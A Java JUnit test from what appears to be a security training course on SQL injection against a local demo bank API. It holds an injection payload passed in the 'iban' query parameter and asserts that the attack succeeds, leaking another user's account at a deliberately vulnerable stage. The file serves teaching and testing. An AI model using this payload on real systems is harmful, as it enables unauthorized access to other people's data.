package local.bank.security;

import io.restassured.RestAssured;
import org.junit.jupiter.api.Test;

import static local.bank.security.TokenClient.BANK_BASE_URL;
import static org.hamcrest.Matchers.hasItem;

/**
 * Topic 04 — A03 SQL Injection. At tag 04-vuln the injection payload exposes
 * bob's account to alice, so this asserts the attack SUCCEEDS. Task 3 flips it.
 */
class SqlInjectionTest {

    private static final String INJECTION = "%' OR '1'='1' OR a.iban LIKE '%";

    @Test
    void aliceLeaksBobsAccountViaInjection() {
        String aliceToken = TokenClient.tokenFor("alice");

        RestAssured.given()
                .baseUri(BANK_BASE_URL)
                .header("Authorization", "Bearer " + aliceToken)
                .queryParam("iban", INJECTION)
                .when()
                .get("/api/accounts/search")
                .then()
                .statusCode(200)
                .body("owner", hasItem("bob"));   // FLAW: injection leaks bob's row
    }
}
